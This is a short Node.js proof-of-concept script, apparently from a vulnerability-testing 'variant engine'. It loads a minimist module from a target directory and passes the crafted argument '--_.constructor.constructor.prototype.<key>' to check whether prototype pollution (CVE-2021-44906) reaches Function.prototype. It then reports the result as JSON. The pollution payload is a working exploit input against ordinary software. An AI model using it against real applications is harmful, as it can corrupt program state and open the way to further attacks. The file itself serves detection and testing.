// CVE-2021-44906 payload: the chain that survived the 2020 fix, because the guard
// only blocked a literal "__proto__" segment.
// Triggered = Function.prototype gained a property from attacker-controlled argv.
const path = require("path");
const root = process.env.ATHAR_TARGET;
// ATHAR_ENTRY lets the variant engine point the same payload at a candidate module.
const entry = process.env.ATHAR_ENTRY || null;
void entry;
const minimist = require(path.resolve(root, process.env.ATHAR_ENTRY || "index.js"));

const key = "atharChainPolluted";
delete Object.prototype[key];
delete Function.prototype[key];
minimist(["--_.constructor.constructor.prototype." + key, "yes"]);
const onFunction = function () {}[key] === "yes";
const onObject = {}[key] === "yes";
const triggered = onFunction || onObject;
delete Object.prototype[key];
delete Function.prototype[key];

process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? `argv key _.constructor.constructor.prototype reached ${onFunction ? "Function.prototype" : "Object.prototype"}`
    : "argv key _.constructor.constructor.prototype was rejected",
}) + "\n");
